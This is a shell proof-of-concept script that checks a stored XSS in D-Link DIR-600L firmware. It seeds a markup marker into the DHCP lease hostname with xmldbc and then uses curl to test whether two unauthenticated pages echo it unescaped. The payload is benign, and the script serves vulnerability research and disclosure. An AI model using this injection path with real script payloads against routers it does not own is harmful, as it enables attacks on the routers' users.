#!/bin/sh
# D-Link DIR-600L rev B 2.17b02 — stored XSS through the DHCP lease hostname.
#
# The chain: a LAN DHCP client supplies option 12 (hostname) -> udhcpd records the lease ->
# UPDATELEASES publishes it into /runtime/inf:<n>/dhcps4/leases -> the unauthenticated web pages
# echo it unescaped inside <option>.
#
# This script verifies the SINK (markup emitted live by the unauthenticated page). Step 1 needs
# access to the device's configuration database (a test device or the device shell); step 2 is a
# plain unauthenticated HTTP GET.
#
# usage: poc.sh <router-lan-ip> [port]        step 2 against an already published lease
#        poc.sh --seed <router-lan-ip> [port] step 1 and 2 via the web UI's own config path
# 

IP=${1:?usage: poc.sh [--seed] <router-lan-ip> [port]}
PORT=80
SEED=0
if [ "$1" = "--seed" ]; then SEED=1; IP=$2; PORT=${3:-80}; else PORT=${2:-80}; fi
MARK='<b>PWNMARK</b>'

if [ "$SEED" = "1" ]; then
    echo "[*] seed the lease hostname the way updateleases writes it (needs device access)"
    echo "    xmldbc -s /runtime/inf:1/dhcps4/leases/entry:1/hostname \"$MARK\""
fi

echo "[*] GET http://$IP:$PORT/bsc_lan.php without any cookie"
BODY=$(curl -s --max-time 25 "http://$IP:$PORT/bsc_lan.php" 2>/dev/null)
if [ -z "$BODY" ]; then
    echo "[-] no response"; exit 1
fi
N=$(echo "$BODY" | grep -c 'PWNMARK')
echo "    payload occurrences: $N"
echo "$BODY" | grep -n -m2 'PWNMARK' | sed 's/^/    /'

if echo "$BODY" | grep -q '<b>PWNMARK</b>'; then
    echo "[+] VULNERABLE: the hostname is emitted as live markup, not as escaped text"
else
    echo "[i] payload not present as markup (lease not published, or the value is escaped)"
fi

echo "[*] same value from the MAC filter page"
BODY2=$(curl -s --max-time 25 "http://$IP:$PORT/adv_mac_filter.php" 2>/dev/null)
if echo "$BODY2" | grep -q '<b>PWNMARK</b>'; then
    echo "[+] VULNERABLE: markup also present in /adv_mac_filter.php"
else
    echo "[i] /adv_mac_filter.php: payload not present as markup"
fi

echo "[i] control: a plain hostname (e.g. labhost) is printed as text in the same element"
